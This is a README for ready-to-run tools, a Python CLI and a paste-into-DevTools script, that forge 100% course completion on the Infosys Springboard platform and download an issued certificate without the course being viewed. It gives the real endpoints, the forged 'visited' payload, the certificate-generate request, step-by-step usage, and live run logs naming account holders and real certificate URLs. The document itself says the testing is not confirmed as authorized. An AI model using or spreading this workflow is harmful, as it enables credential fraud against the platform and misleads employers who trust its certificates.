# Springboard Certificate Bypass PoC

**FINDING-01 — External Vendor Content Completion Bypass → Certificate Without Viewing the Course**

> **Authorized own-account testing only.** Use your own account and session.
> Never commit `curl.txt` or share tokens/cookies. Do not test against other
> users, other tenants, or third-party platforms (Skillsoft/Percipio).

---

## At a Glance

| Item | Details |
|---|---|
| Finding | [FINDING-01](findings/FINDING-01-external-content-completion-bypass.md) — **CONFIRMED** on tester's own accounts |
| Target | `https://infyspringboard.onwingspan.com` |
| Vulnerability class | Business Logic / Integrity — completion state forgery |
| Severity | P2/P3 Business Logic · CVSS 3.1 **6.5 Medium** (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`) |
| Default content | `lex_auth_0140053589327298567054` — *C Programming* (external Skillsoft learning path) |
| Tooling | `poc_certificate_bypass.py` v1.3 (Python CLI) · `console_poc.js` v1.0 (Browser Console) |
| Developer | **Shashank** |
| Program / scope | **UNCONFIRMED** — do not submit until program scope and authorization are confirmed |

**Contents:** [Overview](#overview) · [Root Cause](#root-cause) · [Features](#features) · [Requirements](#requirements) · [Files](#files) · [Python CLI Quick Start](#quick-start--python-cli) · [Browser Console Quick Start](#quick-start--browser-console-no-install) · [cURL Reference](#curl-parsing-reference) · [CLI Reference](#cli-reference) · [Console Reference](#browser-console-reference) · [Execution Flow](#execution-flow--payloads) · [Cross-Platform Support](#cross-platform-support) · [Example Run](#example-run) · [Test Record](#test--verification-record) · [Troubleshooting](#troubleshooting) · [Security & Scope](#security-scope--evidence)

---

## Overview

This engagement contains two PoC implementations of **FINDING-01**, both
reproducing the same issue end-to-end on the tester's own account:

1. **`poc_certificate_bypass.py`** — interactive, colorized Python CLI for
   Windows, Linux and macOS. It reads the logged-in session from a copied
   browser **cURL command** (`curl.txt`), auto-extracts session values, asks
   only for anything missing, and drives the full certificate flow.
2. **`console_poc.js`** — zero-install Browser Console edition. Paste it into
   DevTools while logged in on the course page; it auto-detects the session
   token, `wid` and content id, runs the flow, and downloads the PDF.

Both tools:

- Forge course completion by sending a client-controlled `visited` array to
  `progress/v1/progress/calculate` — **without opening or viewing the course**.
- Confirm completion through `progress/v1/progress/eligibility`.
- Check certificate eligibility, trigger `certificate/generate` only when
  needed, poll for `certificateURL`, and download the issued PDF.

---

## Root Cause

The platform distinguishes completion paths for external, vendor-provided
content. The explicit path is blocked:

- `progress/eligibility` reports `allowMarkAsComplete: false`,
  `markAsCompleteReason: "external.vendor.provided"`.
- Sending `markAsComplete: true` to `progress/calculate` is rejected with
  `code: "markAsComplete.not.allowed"`, `reason: "external.vendor.provided"`.

However, the generic progress calculation endpoint
`POST /progress/v1/progress/calculate` trusts the client-supplied `visited`
array and `maxSize`. Supplying `maxSize: 10` with `visited: [1..10]` is treated
as 10/10 = full completion:

| Stage | Before forgery | After `visited:[1..10]` |
|---|---|---|
| Progress eligibility | `status: "Not Started"`, `progress: null` | `status: "Completed"`, `progress: 1.0`, `firstCompletedBy: "wingspan"` |
| Certificate eligibility | `userEligible: false`, `reason: "content.not.completed"` | `userEligible: true`, `reason: ""` |
| Certificate generate | HTTP `500` `restCall.error` (no completion) | HTTP `202` accepted → `certificateURL` issued |
| Course viewing | Course never opened in Wingspan player | Certificate PDF available publicly |

**Impact:** any authenticated learner can forge 100% completion for external
Skillsoft/Percipio learning paths that offer completion certificates, producing
a legitimate, publicly verifiable credential without consuming the content.
The same client-trusted `visited` logic affects general progress completion.

---

## Features

### Python CLI (`poc_certificate_bypass.py`)

- **cURL auto-fetch** from a `.txt` file — supports Chrome *Copy as cURL*
  (bash/zsh), Windows `cmd` (`^"` escaping), PowerShell quoting and backtick
  line continuation.
- **Array-safe body parsing** — handles JSON bodies where `content_id` /
  `user_id` are arrays (e.g. `progress/fetch`); lists `[1]..[N]` candidates and
  lets you choose an index or paste a single id.
- **Cross-platform** — Windows, Linux and macOS; no OS-specific dependencies;
  ANSI colors auto-enabled on Windows Terminal and native on POSIX terminals;
  UTF-8 output handling with stream reconfiguration.
- **Zero hardcoded secrets** — every value is read from the cURL file or
  prompted at runtime; token/cookie hints are never echoed.
- **Colorized output** — banner, step headers, status tags (`INFO`, `OK`,
  `WARN`, `FAIL`), colored HTTP statuses and formatted JSON.
- **Automatic PDF download** to `certificate_output/`.
- **Safe fallbacks** — expired/invalid JWT detection, 401 guidance, missing
  curl-file prompts, early stop on baseline 400/401.

### Browser Console (`console_poc.js`)

- **No installation** — paste into DevTools Console on the logged-in course
  page; no Python or cURL file required.
- **Automatic session detection** — reads the Bearer JWT from
  `localStorage.kc`, falls back to storage scanning, then a manual paste prompt.
- **JWT claims** — derives `wid`, name and email; verifies expiry before
  sending requests; prints only a masked token summary.
- **Automatic content detection** — extracts `lex_auth_...` from the current
  page URL, with a one-time prompt fallback.
- **One confirmation dialog** — shows account and course id before mutating
  anything.
- **Automatic PDF download** via Blob link; if blocked, opens the certificate
  URL in a new tab.
- **Host guard** — runs only on `*.onwingspan.com` (override:
  `window.ISB_POC_CONFIG.allowAnyHost = true` for local testing only).

### Output & Safety

- No full JWT, cookie value or refresh token is printed or written to logs.
- Test artifacts are local only: `curl.txt` and `certificate_output/` are
  covered by `.gitignore`.
- Both tools stop with an actionable message when the session is missing,
  expired or unauthorized (HTTP 400/401).

---

## Requirements

### Python CLI

| OS | Command | Notes |
|---|---|---|
| Windows 10/11 | `python` or `py -3` | Windows Terminal / PowerShell 7 recommended; ANSI enabled automatically |
| Linux | `python3` | Any modern UTF-8 terminal |
| macOS | `python3` | Terminal.app / iTerm2 |

- Python **3.9+** (tested on Python 3.14.5, Windows 11)
- [`requests`](https://pypi.org/project/requests/)

```bash
python  -m pip install requests      # Windows
python3 -m pip install requests      # Linux / macOS
```

The CLI uses only the Python standard library + `requests` — no shell scripts,
no OS-specific commands, no compiled dependencies.

### Browser Console

- Modern Chrome, Edge, Firefox or Safari with DevTools.
- An authenticated session on `https://infyspringboard.onwingspan.com`.
- No dependencies.

---

## Files

| Path | Purpose |
|---|---|
| `poc_certificate_bypass.py` | Python CLI PoC (`v1.3`, cross-platform) |
| `console_poc.js` | Browser Console PoC (`v1.0`) |
| `README.md` | This guide |
| `curl.txt` *(you create, gitignored)* | Copied browser cURL command with your own session — **keep private, never commit** |
| `certificate_output/certificate_<contentId>.pdf` *(generated, gitignored)* | Downloaded certificate PDF |
| `findings/FINDING-01-external-content-completion-bypass.md` | Full finding write-up and evidence index |
| `findings/FINDINGS-INDEX.md` | Findings index and verification status |
| `findings/evidence/` | Captured responses, test logs and issued certificate PDF |
| `authorization.md` | Authorization gate and active test log |
| `.gitignore` | Excludes `curl.txt`, `certificate_output/` and `__pycache__/` |

---

## Quick Start — Python CLI

### 1. Capture a cURL command from your logged-in session

1. Open `https://infyspringboard.onwingspan.com` in Chrome/Edge while logged in.
2. DevTools → **Network** → select any request to `infyspringboard.onwingspan.com`
   (e.g. the eligibility or progress call).
3. Right-click → **Copy** → **Copy as cURL (bash)** (or `cmd` / PowerShell).
4. Save it as `curl.txt` in the engagement directory.

> Any logged-in API request works — the CLI needs the `authorization` header
> (Bearer JWT) and, if present, `cookie`, `wid`, `org`, `rootorg`, etc. If the
> URL/body contains `user_id` and `content_id`, those are auto-detected too.

### 2. Run the tool

**Windows (PowerShell / CMD):**

```powershell
cd D:\AI-Skills\pentest-hacker\engagements\infyspringboard-onwingspan
python poc_certificate_bypass.py
```

**Linux / macOS:**

```bash
cd /path/to/engagements/infyspringboard-onwingspan
python3 poc_certificate_bypass.py
```

**Custom cURL file path (any OS):**

```bash
python  poc_certificate_bypass.py --curl-file "C:\path\to\curl.txt"   # Windows
python3 poc_certificate_bypass.py --curl-file "/path/to/curl.txt"     # Linux / macOS
```

Alternatively, paste the cURL command directly at the `curl.txt path` prompt.

### 3. Accept or override auto-extracted values

Press `Enter` on each prompt to accept the parsed value. For multi-content
`progress/fetch` curls, the CLI lists `[1]..[N]`; enter an index or paste a
specific id.

### 4. Result

The certificate PDF is saved to
`certificate_output/certificate_<contentId>.pdf`, and the script prints a
colorized summary with the public `certificateURL`.

---

## Quick Start — Browser Console (No Install)

`console_poc.js` is intended for users who do not want to set up Python or
capture cURL files.

1. Log in to `https://infyspringboard.onwingspan.com` and open the course
   overview page. The URL contains a content id, e.g.
   `/web/en/app/toc/lex_auth_0140053589327298567054/overview`.
2. Press **F12** (Windows/Linux) or **Cmd+Option+J** (macOS), then open the
   **Console** tab.
3. If Chrome displays *"Warning: Don't paste code you don't understand into the
   DevTools Console..."*, type `allow pasting` and press Enter.
4. Open `console_poc.js`, copy the entire file, paste it into the Console and
   press Enter.
5. A confirmation dialog shows your account and the detected course id.
   Click **OK** to continue.
6. The script prints each step, issues/detects the certificate, and downloads
   `certificate_<contentId>.pdf` via the browser (or opens the certificate URL
   in a new tab if the download is blocked).

The script runs only on `*.onwingspan.com`, never prints the full token, and
only affects the logged-in user's own account.

---

## cURL Parsing Reference

### Supported formats

**Bash / zsh (`Copy as cURL (bash)`):**

```bash
curl 'https://infyspringboard.onwingspan.com/api-gw/wn-apis/infosysheadstart/progress/v1/progress/eligibility' \
  -H 'accept: application/json, text/plain, */*' \
  -H 'authorization: Bearer <JWT>' \
  -H 'cookie: <cookies>' \
  -H 'org: infosysheadstart' \
  -H 'rootorg: infosysheadstart' \
  -H 'user-agent: Mozilla/5.0 ...' \
  --data-raw '{"content_id":"<contentId>","user_id":"<wid>"}'
```

**Windows cmd (`Copy as cURL (cmd)`):**

```cmd
curl.exe ^"https://infyspringboard.onwingspan.com/api-gw/...^" ^
  -H ^"authorization: Bearer <JWT>^" ^
  -H ^"cookie: <cookies>^" ^
  --compressed
```

**PowerShell line continuation (backtick):** supported as well.

Accepted flags include `-H`/`--header`, `-b`/`--cookie`, `--data-raw`/`--data`/
`--data-binary`/`-d`, `-A`/`--user-agent`, `-e`/`--referer`, `--url`; harmless
flags such as `--compressed`, `-k`, `-s`, `-L` are ignored.

### Auto-extracted values

| Value | Source in cURL | Fallback |
|---|---|---|
| Base URL / origin | First URL argument | Prompt (default target) |
| Bearer JWT | `authorization: Bearer ...` header | Prompt (required) |
| Cookie header | `cookie:` header or `-b` / `--cookie` | Prompt (optional) |
| `wid` | `wid` header, query `user_id`, body `userId`/`user_id`, or JWT `wid` claim | Prompt (required) |
| `content_id` | Query `content_id` / `identifier`, or body `contentId` / `content_id` / `identifier` (string or array; first item / `1..N` picker) | Prompt (default C Programming) |
| `org` / `rootorg` | Headers, query, JWT claim | Prompt (default `infosysheadstart`) |
| `langcode` / `locale` | Headers or query | Prompt (default `en`) |
| `User-Agent`, `Referer`, `Origin`, `hostpath` | Respective headers | Safe defaults |

---

## CLI Reference

### Interactive prompts

| # | Prompt | Default source | Notes |
|---|---|---|---|
| 1 | `curl.txt path` | `./curl.txt` if present | Or paste a raw `curl ...` command; `Enter` skips parsing |
| 2 | `Base URL` | cURL URL origin | e.g. `https://infyspringboard.onwingspan.com` |
| 3 | `root org` | cURL `rootorg` / `org` header | default `infosysheadstart` |
| 4 | `Your wid (user id)` | header/query/body/JWT | **required** |
| 5 | `Content id` | query/body (array-aware) | If multiple ids: shows `[1]..[N]` and prompts `Content id (1-N or paste id)`; otherwise default `lex_auth_0140053589327298567054` |
| 6 | `maxSize / visited steps` | — | default `10`; positive integer |
| 7 | `Bearer JWT` | `authorization` header | **required**; not echoed in hint (`[from curl]`) |
| 8 | `Cookie header` | `cookie` header / `-b` | optional; type `none` to clear |
| 9 | `langcode` | header/query | default `en` |
| 10 | `locale` | header/query | default `en` |

### Flags

```text
usage: poc_certificate_bypass.py [-h] [--curl-file PATH] [--no-color | --color] [--version]

FINDING-01 PoC — Infosys Springboard external vendor content completion bypass
-> certificate without viewing the course.

options:
  -h, --help            show this help message and exit
  --curl-file PATH      Path to .txt file containing a copied browser cURL command
  --no-color            Disable ANSI colors (always wins; also via NO_COLOR env)
  --color               Force ANSI colors even when output is not a TTY
                        (overrides NO_COLOR/auto-detect; also via FORCE_COLOR=1)
  --version             show program's version number and exit

Dev: Shashank  |  Authorized own-account testing only.
```

Color precedence: `--no-color` > `--color` / `FORCE_COLOR=1` >
`NO_COLOR` / TTY auto-detection.

---

## Browser Console Reference

### Auto-detection

| Value | Source |
|---|---|
| Bearer JWT | `localStorage.kc.token` (primary); fallback: scan `localStorage` / `sessionStorage` for JWT values; final fallback: manual prompt |
| `wid` | JWT `wid` claim |
| Name / email | JWT claims (printed; token masked) |
| Content id | Current page URL `lex_auth_...` (or one-time prompt) |
| Org | `infosysheadstart` (override via `ISB_POC_CONFIG.rootOrg`) |

### Optional configuration

Set this in the Console before pasting/running the script:

```js
window.ISB_POC_CONFIG = {
  contentId: 'lex_auth_0140053589327298567054', // override URL detection
  maxSize: 10,
  rootOrg: 'infosysheadstart',
  confirm: true,    // set false to skip the confirmation popup
  download: true,   // auto-download the PDF
  pollAttempts: 12,
  pollDelayMs: 5000
};
```

The result object is stored in `window.__ISB_POC_RESULT__` after completion.
The script guards against concurrent runs via `window.__ISB_POC_RUNNING`.

---

## Execution Flow & Payloads

### Flow

| Step | Action | Endpoint |
|---|---|---|
| `STEP 0/5` | Load session values (cURL file or browser storage), show masked summary, confirm/override | — |
| `STEP 1/5` | Baseline certificate eligibility (read-only) | `GET /certificate-consumer/v1/certificate/eligibility?user_id_type=wid&user_id=<wid>&content_id=<id>` |
| `STEP 2/5` | Progress eligibility before → `visited:[1]` warm-up → `visited:[1..N]` full → progress eligibility after (expects `status:"Completed"`) | `POST /progress/v1/progress/eligibility`, `POST /progress/v1/progress/calculate` with `x-wingspan-caller: wingspan` |
| `STEP 3/5` | Certificate eligibility after completion; if no `certificateURL`, continue to generate | `GET /certificate-consumer/v1/certificate/eligibility` |
| `STEP 4/5` | Generate certificate | `POST /certificate-consumer/v1/certificate/generate` |
| `STEP 5/5` | Poll eligibility every 5 s (up to 12 attempts) for `certificateURL` | `GET /certificate-consumer/v1/certificate/eligibility` |
| `DOWNLOAD` | Download issued PDF | `certificateURL` (public S3/CloudFront) |

All API requests go to
`<base>/api-gw/wn-apis/<rootOrg>/...` with the learner's Bearer JWT and standard
application headers (`wid`, `org`, `rootorg`, `langcode`, `locale`, `hostpath`,
`Origin`, `Referer`, `User-Agent`).

### Progress forgery payload

```json
{
  "maxSize": 10,
  "visited": [1, 2, 3, 4, 5, 6, 7, 8, 9, 10],
  "contentId": "lex_auth_0140053589327298567054",
  "userId": "<wid>"
}
```

### Generate payload

```json
{
  "identifier": "lex_auth_0140053589327298567054",
  "userId": "<wid>",
  "contentId": "lex_auth_0140053589327298567054",
  "userIdType": "wid"
}
```

---

## Cross-Platform Support

| Area | Windows | Linux | macOS |
|---|---|---|---|
| Launcher | `python` / `py -3` | `python3` | `python3` |
| ANSI colors | Auto-enabled via Win32 `SetConsoleMode` (VT processing) on Windows 10+ | Native | Native |
| Non-TTY output | Colors auto-off; use `--color` / `FORCE_COLOR=1` to force | Same | Same |
| Paths | `pathlib.Path` + `expanduser()`, supports `C:\...` and UNC paths | POSIX paths | POSIX paths |
| `curl.txt` line endings | LF or CRLF | LF | LF |
| cURL formats | Chrome cmd (`^"`), PowerShell, bash-style | bash/zsh (`\` + single quotes) | bash/zsh |
| UTF-8 terminal output | Streams reconfigured to UTF-8 with replacement | Same | Same |
| PDF download | Binary write via `pathlib`, OS-independent | Same | Same |
| Console edition | Chrome/Edge/Firefox/Safari DevTools | Same | Same |
| Dependencies | `requests` only | `requests` only | `requests` only |

No OS-specific modules are imported at load time: the Windows ANSI helper
imports `ctypes` lazily and only runs when `os.name == "nt"`.

---

## Example Run

Latest live run: own second account, **C Programming** (2026-12-23 19:40 UTC).

```text
╔══════════════════════════════════════════════════════════════════════════╗
║  SPRINGBOARD CERT BYPASS  ·  v1.3                                        ║
║  FINDING-01 — External vendor content completion bypass                  ║
║  Dev      : Shashank                                                     ║
║  Target   : infyspringboard.onwingspan.com                               ║
║  Usage    : Authorized own-account testing only                          ║
╚══════════════════════════════════════════════════════════════════════════╝

━━ STEP 0/5  Session input (auto from curl command) ━━━━━━━━━━━━━━━━━━━━━━
  [INFO] Platform : Windows 11  ·  Python 3.14.5
  [INFO] Base origin : https://infyspringboard.onwingspan.com
  [INFO] Bearer JWT  : eyJhbGciOi...pahRtw  (auto)
  [INFO] wid         : <own-account-wid>
  [INFO] content id  : [1] lex_auth_013817337850740736216
                       [2]..[6] (other candidates parsed from progress/fetch curl)
  [INFO] Selected content : lex_auth_0140053589327298567054 (C Programming)
  [INFO] Account : <own-account-email>
  [INFO] Token exp: 2026-12-24 14:02:04 UTC  (18.4h remaining)

━━ STEP 1/5  Baseline certificate eligibility (read-only) ━━━━━━━━━━━━━━━━
      HTTP 200
      { "reason": "content.not.completed", "contentEligible": true, "userEligible": false }

━━ STEP 2/5  Forge progress completion (visited array) ━━━━━━━━━━━━━━━━━━━
      progress/eligibility before -> HTTP 200
        "status": "Not Started", "allowMarkAsComplete": false,
        "markAsCompleteReason": "external.vendor.provided"
      calculate [warm-up visited:[1]] -> HTTP 200
        state -> progress=0.1
      calculate [full visited:[1..10]] -> HTTP 200
        state -> progress=1.0 | firstCompletedBy=wingspan
      progress/eligibility after -> HTTP 200
        "status": "Completed", "progress": 1.0
  [ OK ] Progress is now Completed (no course viewing happened).

━━ STEP 3/5  Certificate eligibility after completion ━━━━━━━━━━━━━━━━━━━━
      HTTP 200
      { "userEligible": true, "contentEligible": true, "certificateURL": null }

━━ STEP 4/5  Generate certificate (POST) ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
      generate -> HTTP 202
  [ OK ] Generate accepted (HTTP 202).

━━ STEP 5/5  Poll certificate eligibility for certificateURL ━━━━━━━━━━━━━
      poll  1: HTTP 200  userEligible=True  certificateURL=https://...pdf
  [ OK ] Certificate issued.

━━ DOWNLOAD  certificate PDF ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
      download -> HTTP 200  content-type=application/pdf
  [ OK ] Saved: certificate_output/certificate_lex_auth_0140053589327298567054.pdf (216376 bytes)

  DONE — FINDING-01 reproduced on your own account   (7.0s)
```

---

## Test & Verification Record

### Summary

| # | Date (UTC) | Tool / version | Account | Content | Flow | PDF | Evidence |
|---|---|---|---|---|---|---|---|
| 1 | 2026-12-23 18:54 | Manual validation | Own account #1 (`Shashank Mishra`) | C Programming | Baseline 500 → forged `visited` → generate `202` → cert | 216,171 B · `.../c77b8f79-40e4-4680-ba8f-a6a76b27266a.pdf` | `evidence/01`–`10` |
| 2 | 2026-12-23 19:21 | CLI v1.2 | Own account #1 | C Programming | Existing cert detected → PDF downloaded (generate skipped) · `1.7s` | 216,171 B · same URL | `evidence/12` |
| 3 | 2026-12-23 19:30–19:31 | CLI v1.3 | Own account #2 (`Tarun Sangreshi`) | Final Exam: C Programming Proficiency (`lex_auth_013817337850740736216`) | Fresh: `visited` → Completed → generate `202` → poll → PDF · `7.1s`; follow-up `1.8s` | 219,407 B · `.../db547af5-b762-4c89-a718-91c1ee2aa13e.pdf` | `evidence/13` |
| 4 | 2026-12-23 19:40 | CLI v1.3 | Own account #2 (`Tarun Sangreshi`) | C Programming (`lex_auth_0140053589327298567054`) | Fresh: `visited:[1]` → `0.1`; `visited:[1..10]` → `1.0`/`Completed` → generate `202` → poll 1 → PDF · `7.0s` | 216,376 B · `.../38ea7510-3da9-4680-95d3-5264c86bc9e5.pdf` | `evidence/14` |

### Detailed record — latest live run (Python CLI v1.3)

| Field | Result |
|---|---|
| Date | 2026-12-23 19:40 UTC (2026-12-24 IST) |
| Platform | Windows 11 · Python 3.14.5 |
| Account | Own second account — `Tarun Sangreshi` |
| Command | `python poc_certificate_bypass.py --curl-file curl.txt --no-color` |
| Selected content | `lex_auth_0140053589327298567054` — **C Programming** (external Skillsoft learning path) |
| Result | Exit code `0`, completed in `7.0s` |
| Flow | Baseline `HTTP 200` (`userEligible:false`, `reason:"content.not.completed"`, `contentEligible:true`); progress `Not Started`, `allowMarkAsComplete:false`, `markAsCompleteReason:"external.vendor.provided"` → `visited:[1]` → `progress 0.1` → `visited:[1..10]` → **`progress 1.0`**, **`Completed`**, `firstCompletedBy:"wingspan"` → certificate eligibility `userEligible:true` → generate **`HTTP 202`** → poll 1 returned `certificateURL` → PDF `HTTP 200`, `application/pdf`, **216,376 bytes** |
| Certificate URL | `https://infyspringboard.onwingspan.com/public-assets/infosysheadstart/cert/lex_auth_0140053589327298567054/38ea7510-3da9-4680-95d3-5264c86bc9e5.pdf` |
| Output | `certificate_output/certificate_lex_auth_0140053589327298567054.pdf` |
| SHA-256 | `114C56B10C451E090574AFFAE2A8DB7210E25A79DC90AFCC4C13C64F88857209` |
| PDF text | *Tarun Sangreshi — C Programming — December 23, 2026* |
| Log | `findings/evidence/14-poc-script-test-tarun-c-programming.txt` (token masked — no full JWT/cookie present) |

### Detailed record — own second account, `progress/fetch` array body (Python CLI v1.3)

| Field | Result |
|---|---|
| Date | 2026-12-23 19:30–19:31 UTC (2026-12-24 IST) |
| Account | Own second account — `Tarun Sangreshi` |
| Command | `python poc_certificate_bypass.py --curl-file curl.txt --no-color` |
| Auto-extraction | `progress/v1/progress/fetch` body contained **6 content IDs in an array** → listed `[1]..[6]`, prompt `Content id (1-6 or paste id)`; selected `[1]` = `lex_auth_013817337850740736216`; `wid`, JWT, 3 cookies and headers captured; token masked in logs |
| Content | **Final Exam: C Programming Proficiency** — external Skillsoft course |
| Result | Exit code `0`; first run `7.1s` (fresh completion + generate), follow-up `1.8s` (already issued → download) |
| Flow | Baseline `HTTP 200` (`userEligible:false`, `reason:"content.not.completed"`, `contentEligible:true`) → progress `Not Started` → `visited:[1]` → `0.1`; `visited:[1..10]` → `1.0`, `Completed` (`firstCompletedBy:"wingspan"`) → eligibility `userEligible:true` → generate **`HTTP 202`** → poll returned `certificateURL` → PDF `HTTP 200`, `application/pdf`, **219,407 bytes** |
| Certificate URL | `https://infyspringboard.onwingspan.com/public-assets/infosysheadstart/cert/lex_auth_013817337850740736216/db547af5-b762-4c89-a718-91c1ee2aa13e.pdf` |
| Output | `certificate_output/certificate_lex_auth_013817337850740736216.pdf` |
| SHA-256 | `47EED275AA59799CCE29F915E079388F2E5A5C3D91FC04ECD199919013F1C8CA` |
| PDF text | *Tarun Sangreshi — Final Exam: C Programming Proficiency — December 23, 2026* |
| Log | `findings/evidence/13-poc-script-test-second-account.txt` (token masked — no full JWT/cookie present) |

### Detailed record — own first account (Python CLI v1.2)

| Field | Result |
|---|---|
| Date | 2026-12-23 19:21 UTC (2026-12-24 IST) |
| Account | Own first account — `Shashank Mishra` |
| Command | `python poc_certificate_bypass.py --curl-file <temp curl.txt> --no-color` |
| Result | Exit code `0`, completed in `1.7s` |
| Auto-extraction | Base URL, JWT, `wid`, `content_id`, `org`, `rootorg`, `langcode`, `locale`, `User-Agent` — all correct; token masked in logs |
| Flow | Baseline `HTTP 200` → progress calculate `HTTP 200` (warm-up + full, `progress:1.0`) → `Completed` → eligibility `HTTP 200` (`userEligible:true`) → existing `certificateURL` detected → PDF `HTTP 200`, `application/pdf`, **216,171 bytes** |
| Output / SHA-256 | `certificate_lex_auth_0140053589327298567054.pdf` — SHA-256 matched `evidence/10-issued-certificate.pdf` |
| Log | `findings/evidence/12-poc-script-test-output.txt` (token masked — no full JWT/cookie present) |

*(In this run the certificate was already issued from the earlier manual
validation, so the CLI detected the existing `certificateURL` and skipped
re-generation, then downloaded the PDF. Test 4 later covered the full fresh
flow on the same content for the second own account.)*

### Cross-platform & Browser Console verification

| Check | Scope | Result |
|---|---|---|
| Python compile | `python -W error -m py_compile poc_certificate_bypass.py` | PASS — no warnings |
| Cross-platform color hooks | Forced color, `--no-color`, POSIX ANSI no-op, PowerShell backtick cURL parsing | PASS |
| cURL parser regressions | bash, Windows cmd escaping, POST body, array body | PASS |
| Browser Console syntax | `node --check console_poc.js` | PASS |
| Browser Console mock tests | 2 scenarios: fresh completion + generate + poll + Blob download; existing certificate → generate skipped + download | PASS |
| Browser Console secret handling | Automated assertion that full JWT is never written to Console logs | PASS |
| Console live browser run | Not yet executed against a live browser session; live endpoint behavior is validated by the CLI and manual runs above | Pending live browser run |

---

## Troubleshooting

| Tool | Symptom | Cause / Fix |
|---|---|---|
| CLI | `HTTP 400` / `Content Not Found` | Wrong `content_id`, or id was parsed from an array incorrectly. v1.3+ lists `[1]..[N]` candidates — choose the right index or paste a single id. Baseline 400 stops early. |
| CLI | `HTTP 401` | Token/cookie invalid or copied from a different origin. Copy a fresh cURL from a logged-in `infyspringboard.onwingspan.com` request. |
| CLI | `This JWT looks expired` | Get a fresh Bearer token from DevTools and update `curl.txt` / re-run. |
| CLI | `This does not look like a JWT` | Ensure the full `authorization` header value was copied; the parser strips `Bearer `. |
| CLI | `curl file not found` | Place `curl.txt` next to the script or pass `--curl-file "C:\path\curl.txt"`. |
| CLI | `Could not extract any session values` | Re-copy using *Copy as cURL*; ensure the command contains the `authorization` header (and `curl` prefix). |
| CLI | `Expected status 'Completed' but got ...` | `maxSize` does not match the content's step count, or the session lacks access. Check eligibility and adjust `maxSize` (default `10`). |
| CLI | `No certificateURL yet` | Wait a few seconds and re-run; the script detects an existing `certificateURL` and skips generate. |
| CLI | Colors missing / garbled | Use Windows Terminal or PowerShell 7; avoid `--no-color`; ANSI auto-disables when output is redirected or `NO_COLOR` is set. |
| CLI | PDF path | Saved relative to the current working directory under `certificate_output/`. |
| Console | `No logged-in token found` | Log in, refresh the page, then re-run; the script reads `localStorage.kc`. |
| Console | `Token expired` | Refresh the page / log in again and re-run. |
| Console | `No content id` | Open the course overview page (URL contains `lex_auth_...`) and re-run, or set `window.ISB_POC_CONFIG.contentId` before running. |
| Console | Nothing pastes / DevTools blocks paste | Type `allow pasting` in the Console and press Enter, then paste again. |
| Console | Download blocked | Allow multiple downloads / popups for the site, or open the printed `certificateURL` manually. |
| Console | Wrong host message | Run on `https://infyspringboard.onwingspan.com` while logged in. |

---

## Security, Scope & Evidence

### Handling secrets

- `curl.txt` contains a live Bearer JWT and possibly session cookies.
  Keep it local only; never commit it, paste it in chats, or include it in
  reports. `.gitignore` excludes `curl.txt`, `certificate_output/` and
  `__pycache__/`.
- Test logs in `findings/evidence/` are checked to ensure no full JWT/cookie is
  present (tokens are masked in output, e.g. `eyJhbGciOi...pahRtw`).
- If a token or cookie is ever exposed outside the local environment, log out /
  refresh the session to invalidate it.

### Scope and authorization

- **Own account only.** Both tools mutate progress/certificate state for the
  specified `content_id` on the session's own account.
- **No third-party testing.** Skillsoft/Percipio are separate vendors and are
  out of scope unless explicitly authorized.
- **Program status:** no official public Infosys bug bounty program has been
  confirmed. FINDING-01 is validated on the tester's own accounts, but **do not
  submit** until program scope/authorization is confirmed.
- No mass scanning, no DoS, no access to other users' data.

### Evidence

- Full finding write-up: [FINDING-01](findings/FINDING-01-external-content-completion-bypass.md)
- Findings index: [FINDINGS-INDEX.md](findings/FINDINGS-INDEX.md)
- Baseline vs. bypass responses and issued PDFs: `findings/evidence/`
- Latest test log: `findings/evidence/14-poc-script-test-tarun-c-programming.txt`

---

## Credits

- **Developer:** Shashank
- **Finding:** FINDING-01 — External vendor content completion bypass
- **Target:** Infosys Springboard (`infyspringboard.onwingspan.com`)

For authorized security testing and responsible disclosure only.
